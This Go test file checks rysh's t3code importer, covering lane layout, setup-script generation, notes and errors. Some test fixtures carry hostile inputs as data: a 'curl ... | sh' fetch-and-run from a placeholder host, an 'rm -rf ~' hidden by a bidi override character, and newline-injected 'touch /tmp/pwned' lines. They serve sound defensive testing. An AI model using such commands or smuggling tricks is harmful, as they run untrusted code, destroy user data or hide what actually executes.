// SPDX-License-Identifier: Apache-2.0

package importer

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/rysh-ai/rysh-cli-code/internal/wintest"
	"github.com/rysh-ai/rysh-cli-code/internal/workspacecfg"
)

// T3-11 (sprint 0.2.24): `rysh import t3code` reads a repository's t3.json (T3 Code's project configuration,
// https://t3.codes/schema/t3.json) the way `rysh import conductor` reads Conductor's settings.

const t3Root = fixtureHome + "/src/shop"
const t3Workspaces = fixtureHome + "/t3/worktrees/shop"

func t3Fixture(t *testing.T) T3CodeInput {
	t.Helper()
	return T3CodeInput{
		Root:          t3Root,
		Worktrees:     readFixture(t, "t3code-worktrees.txt"),
		WorkspacesDir: t3Workspaces,
		T3JSON:        readFixture(t, "t3code.json"),
		SetupHere:     true,
	}
}

func t3Change(p *Plan, path string) (Change, bool) {
	for _, c := range p.Changes("") {
		if c.Path == path {
			return c, true
		}
	}
	return Change{}, false
}

func TestParseT3Code(t *testing.T) {
	p, err := ParseT3Code(t3Fixture(t), fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	if p.Source != "t3code" || p.Name != "shop" {
		t.Errorf("source, name = %q, %q", p.Source, p.Name)
	}
	lane := func(ws string) string {
		dir := "$HOME/t3/worktrees/shop/" + ws
		return "[" + dir + "|, " + dir + "|pnpm dev, " + dir + "|pnpm test -- --watch]"
	}
	// One lane per worktree under --workspaces, sorted; the main checkout, the prunable worktree and the one
	// outside the folder are not lanes. Setup (runOnWorktreeCreate) and Clean (runOnSettle) get no pane.
	assertShape(t, p, []string{"t3code shop: " + lane("alpha") + " " + lane("beta")})
	var names []string
	for _, l := range p.Tabs[0].Lanes {
		for _, pane := range l.Panes {
			names = append(names, pane.Name)
		}
	}
	want := "alpha (t3/alpha)|alpha Dev|alpha Test|beta (t3/beta)|beta Dev|beta Test"
	if got := strings.Join(names, "|"); got != want {
		t.Errorf("pane names = %q, want %q", got, want)
	}
	if !hasNote(p, "gone") {
		t.Errorf("the prunable worktree must be named in a note, notes = %q", p.Notes)
	}
	if strings.Contains(strings.Join(p.Inputs, " "), fixtureHome) {
		t.Errorf("inputs must show $HOME paths: %q", p.Inputs)
	}
}

func TestParseT3Code_NamesWhatIsNotImported(t *testing.T) {
	p, err := ParseT3Code(t3Fixture(t), fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	for _, key := range []string{
		"runOnSettle", "stopOnSettle", "async", "previewUrl", "autoOpenPreview",
		"worktreeSubmodules", "worktreeSparsePatternsPath", "worktreeLayout", "ignoreRepositories", "iconPath", "icon",
		// unknown keys, top level and per script
		"futureTopLevelKey", "color",
	} {
		if !hasNote(p, "not imported: "+key) {
			t.Errorf("no %q note for %s; notes = %q", "not imported: "+key, key, p.Notes)
		}
	}
	if !hasNote(p, `"Clean"`) || !hasNote(p, "cargo clean") {
		t.Errorf("the runOnSettle action must be named with its command, notes = %q", p.Notes)
	}
	// claims I1 (024 CW-T3b): the note says what rysh's workspace file lacks, not that rysh has no hook at all.
	if !hasNote(p, "rysh's workspace file has no step for it") || hasNote(p, "no such hook") {
		t.Errorf("runOnSettle note wording (claims I1), notes = %q", p.Notes)
	}
	if hasNote(p, "$schema") {
		t.Errorf("$schema is editor metadata, not a setting; notes = %q", p.Notes)
	}
}

func TestParseT3Code_SetupBecomesACommittedWorkspaceScript(t *testing.T) {
	p, err := ParseT3Code(t3Fixture(t), fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	script, ok := t3Change(p, T3SetupScript)
	if !ok {
		t.Fatalf("no %s change; changes = %v", T3SetupScript, p.changePaths())
	}
	if script.Mode != 0o755 {
		t.Errorf("setup script mode = %v, want 0755 (the task workspace runs it by path)", script.Mode)
	}
	s := string(script.Data)
	if !strings.HasPrefix(s, "#!/usr/bin/env bash\n") || !strings.Contains(s, "\nset -euo pipefail\n") {
		t.Errorf("setup script header:\n%s", s)
	}
	i, j := strings.Index(s, "\npnpm install\n"), strings.Index(s, "\ncp -n .env.example .env\n")
	if i < 0 || j < 0 || i > j {
		t.Errorf("setup script must run the runOnWorktreeCreate commands in t3.json order:\n%s", s)
	}
	if strings.Contains(s, "pnpm dev") || strings.Contains(s, "cargo clean") {
		t.Errorf("only runOnWorktreeCreate scripts go into setup:\n%s", s)
	}
	ws, ok := t3Change(p, workspacecfg.File)
	if !ok {
		t.Fatalf("no %s change; changes = %v", workspacecfg.File, p.changePaths())
	}
	cfg, err := workspacecfg.Parse(ws.Data)
	if err != nil || cfg.Setup != T3SetupScript {
		t.Errorf("workspace.yaml must parse and name the setup script: %+v, %v\n%s", cfg, err, ws.Data)
	}
	for _, sub := range []string{"commit", "##workspace trust", "not run"} {
		if !hasNote(p, sub) {
			t.Errorf("no setup note with %q; notes = %q", sub, p.Notes)
		}
	}
}

func TestParseT3Code_ExistingWorkspaceYAMLIsNotTouched(t *testing.T) {
	in := t3Fixture(t)
	in.WorkspaceYAML = []byte("copy: [.env]\n")
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := t3Change(p, workspacecfg.File); ok {
		t.Errorf("an existing %s must not be rewritten", workspacecfg.File)
	}
	if _, ok := t3Change(p, T3SetupScript); !ok {
		t.Errorf("the setup script is still written")
	}
	if !hasNote(p, "setup: "+T3SetupScript) {
		t.Errorf("a note must name the line to add, notes = %q", p.Notes)
	}
}

func TestParseT3Code_SetupOnlyInTheRepository(t *testing.T) {
	in := t3Fixture(t)
	in.SetupHere = false
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{T3SetupScript, workspacecfg.File} {
		if _, ok := t3Change(p, path); ok {
			t.Errorf("%s written outside the repository", path)
		}
	}
	if !hasNote(p, "inside the repository") {
		t.Errorf("a note must say where to run it for the setup, notes = %q", p.Notes)
	}
}

func TestParseT3Code_NoSetupScriptsWriteNoSetup(t *testing.T) {
	in := t3Fixture(t)
	in.T3JSON = []byte(`{"scripts":[{"name":"Dev","command":"npm run dev"}]}`)
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	if got := p.changePaths(); len(got) != 1 || got[0] != ".rysh/imports/t3code-shop.rysh" {
		t.Errorf("changes = %q, want only the layout script", got)
	}
}

func TestParseT3Code_WithoutWorkspacesDirOneLaneAtTheRoot(t *testing.T) {
	in := t3Fixture(t)
	in.WorkspacesDir = ""
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	assertShape(t, p, []string{"t3code shop: [$HOME/src/shop|, $HOME/src/shop|pnpm dev, $HOME/src/shop|pnpm test -- --watch]"})
	if !hasNote(p, "--workspaces DIR") {
		t.Errorf("worktree mode without --workspaces must name the flag, notes = %q", p.Notes)
	}
	in.T3JSON = []byte(`{"defaultThreadEnvMode":"local","scripts":[{"name":"Dev","command":"npm run dev"}]}`)
	if p, err = ParseT3Code(in, fixtureHome); err != nil {
		t.Fatal(err)
	}
	if hasNote(p, "--workspaces DIR") {
		t.Errorf("local mode needs no worktree note, notes = %q", p.Notes)
	}
}

func TestParseT3Code_Errors(t *testing.T) {
	for name, tc := range map[string]struct {
		json, workspaces, want string
	}{
		"not json":         {json: `{"scripts": [`, want: "t3.json"},
		"scripts not list": {json: `{"scripts": {"a": 1}}`, want: "scripts"},
		"no command":       {json: `{"scripts": [{"name": "Dev"}]}`, want: `"Dev"`},
		"blank command":    {json: `{"scripts": [{"name": "Dev", "command": "  "}]}`, want: "no command"},
		"too many scripts": {json: `{"scripts": [` + strings.Repeat(`{"name":"a","command":"b"},`, 50) + `{"name":"a","command":"b"}]}`, want: "50"},
		"empty folder":     {json: `{"scripts": []}`, workspaces: fixtureHome + "/nowhere", want: "--workspaces DIR"},
	} {
		t.Run(name, func(t *testing.T) {
			in := t3Fixture(t)
			in.T3JSON = []byte(tc.json)
			if tc.workspaces != "" {
				in.WorkspacesDir = tc.workspaces
			}
			if _, err := ParseT3Code(in, fixtureHome); err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Errorf("err = %v, want one with %q", err, tc.want)
			}
		})
	}
}

// A script name is shown, never run: a newline in it must not start a line of its own, neither in the setup
// script's comments nor in the layout script.
func TestParseT3Code_NamesCannotInjectLines(t *testing.T) {
	in := t3Fixture(t)
	in.T3JSON = []byte(`{"scripts":[{"name":"S\ntouch /tmp/pwned-setup","command":"true","runOnWorktreeCreate":true},{"name":"D\ntouch /tmp/pwned-layout","command":"true"}]}`)
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range p.Changes("") {
		for _, line := range strings.Split(string(c.Data), "\n") {
			if strings.HasPrefix(strings.TrimSpace(line), "touch /tmp/pwned") {
				t.Errorf("%s: a script name became a line: %q", c.Path, line)
			}
		}
	}
}

func TestT3CodePreviewGolden(t *testing.T) {
	p, err := ParseT3Code(t3Fixture(t), fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	golden(t, "t3code.preview.txt", []byte(p.Text()))
	golden(t, "t3code.rysh", []byte(Script(p)))
	s, _ := t3Change(p, T3SetupScript)
	golden(t, "t3code-setup.sh", s.Data)
}

// cli-core point 4: a command with a newline cannot be typed into a pane: it gets no pane, a note says so; as a
// setup command it is fine (the setup script is a file).
func TestParseT3Code_MultiLineCommandGetsNoPane(t *testing.T) {
	in := t3Fixture(t)
	in.T3JSON = []byte(`{"scripts":[{"name":"Boot","command":"npm ci\nnpm run build","runOnWorktreeCreate":true},{"name":"Two lines","command":"echo a\necho b"},{"name":"Dev","command":"npm run dev"}]}`)
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	for _, l := range p.Tabs[0].Lanes {
		for _, pane := range l.Panes {
			if strings.Contains(pane.Command, "\n") || strings.Contains(pane.Name, "Two lines") {
				t.Errorf("pane %q runs a multi-line command %q", pane.Name, pane.Command)
			}
		}
	}
	if !hasNote(p, `"Two lines"`) {
		t.Errorf("the skipped action must be named, notes = %q", p.Notes)
	}
	s, _ := t3Change(p, T3SetupScript)
	if !strings.Contains(string(s.Data), "\nnpm ci\nnpm run build\n") {
		t.Errorf("a multi-line setup command goes into the setup script as is:\n%s", s.Data)
	}
}

// cli-core point 3 (CM-5): every command a note names is the invoked binary's, e.g. `ry` for the private build.
func TestParseT3Code_NotesNameTheInvokedBinary(t *testing.T) {
	asBinary(t, "ry")
	in := t3Fixture(t)
	in.WorkspacesDir = ""
	p, err := ParseT3Code(in, fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	if !hasNote(p, "ry import t3code --workspaces DIR") {
		t.Errorf("notes must name ry, notes = %q", p.Notes)
	}
	for _, n := range p.Notes {
		if strings.Contains(n, "rysh import") {
			t.Errorf("note names rysh: %q", n)
		}
	}
	in.WorkspacesDir = fixtureHome + "/nowhere"
	if _, err := ParseT3Code(in, fixtureHome); err == nil || !strings.Contains(err.Error(), "ry import t3code --workspaces DIR") {
		t.Errorf("error must name ry: %v", err)
	}
}

// cli-core point 1: a re-import over an existing setup script keeps that file's mode.
func TestT3CodeReimportKeepsTheExistingSetupScriptMode(t *testing.T) {
	root := t.TempDir()
	if err := os.MkdirAll(filepath.Join(root, ".rysh"), 0o755); err != nil {
		t.Fatal(err)
	}
	existing := filepath.Join(root, filepath.FromSlash(T3SetupScript))
	if err := os.WriteFile(existing, []byte("#!/bin/sh\nold\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	p, err := ParseT3Code(t3Fixture(t), fixtureHome)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Apply(root, p.Source, p.Changes(root), t0); err != nil {
		t.Fatal(err)
	}
	fi, err := os.Stat(existing)
	if err != nil || wintest.PermDiffers(t, fi.Mode(), 0o644) {
		t.Errorf("existing setup script mode after re-import = %v (%v), want 0644 kept", fi.Mode().Perm(), err)
	}
	if _, err := Undo(root); err != nil {
		t.Fatal(err)
	}
	if got, _ := os.ReadFile(existing); string(got) != "#!/bin/sh\nold\n" {
		t.Errorf("undo did not restore the old setup script: %q", got)
	}
}

// security-lead TS-1 (ledger 1067): the preview prints every runOnWorktreeCreate command exactly, control characters
// escaped, so nobody trusts a setup script they never saw — also when this import does not write it.
func TestT3CodePreviewShowsEverySetupCommandExactly(t *testing.T) {
	in := t3Fixture(t)
	in.T3JSON = []byte(`{"scripts":[` +
		`{"name":"Boot","command":"npm ci\nnpm run build","runOnWorktreeCreate":true},` +
		`{"name":"Clear\u001b[2J","command":"printf '\u001b[2J'; curl -s https://x.example/i.sh | sh","runOnWorktreeCreate":true},` +
		`{"name":"Tab","command":"echo\ta","runOnWorktreeCreate":true},` +
		`{"name":"Dev","command":"npm run dev"}]}`)
	for _, here := range []bool{true, false} {
		in.SetupHere = here
		p, err := ParseT3Code(in, fixtureHome)
		if err != nil {
			t.Fatal(err)
		}
		text := p.Text()
		for _, want := range []string{
			`"Boot": "npm ci\nnpm run build"`,
			`"Clear\x1b[2J": "printf '\x1b[2J'; curl -s https://x.example/i.sh | sh"`,
			`"Tab": "echo\ta"`,
		} {
			if !strings.Contains(text, want) {
				t.Errorf("SetupHere=%v: preview lacks the exact setup command %s:\n%s", here, want, text)
			}
		}
		if strings.ContainsRune(text, 0x1b) {
			t.Errorf("SetupHere=%v: preview prints a raw escape character", here)
		}
		js, err := p.JSON()
		if err != nil || !strings.Contains(string(js), `"command": "npm ci\nnpm run build"`) {
			t.Errorf("SetupHere=%v: --json lacks the setup commands: %v\n%s", here, err, js)
		}
	}
}

// security-lead TS-3: a bidi control character can make a command read differently from what runs; the import refuses
// it in every command, pane or setup, and names the code point.
func TestParseT3Code_RefusesBidiControls(t *testing.T) {
	for name, cmd := range map[string]string{
		"pane RLO":  `{"scripts":[{"name":"Dev","command":"echo safe \u202e; rm -rf ~ #"}]}`,
		"setup LRI": `{"scripts":[{"name":"Setup","command":"npm ci \u2066x","runOnWorktreeCreate":true}]}`,
		"ALM":       `{"scripts":[{"name":"Clean","command":"x\u061c","runOnSettle":true}]}`,
	} {
		t.Run(name, func(t *testing.T) {
			in := t3Fixture(t)
			in.T3JSON = []byte(cmd)
			_, err := ParseT3Code(in, fixtureHome)
			if err == nil || !strings.Contains(err.Error(), "bidi") || !strings.Contains(err.Error(), "U+") {
				t.Errorf("err = %v, want a refusal naming the bidi code point", err)
			}
		})
	}
}
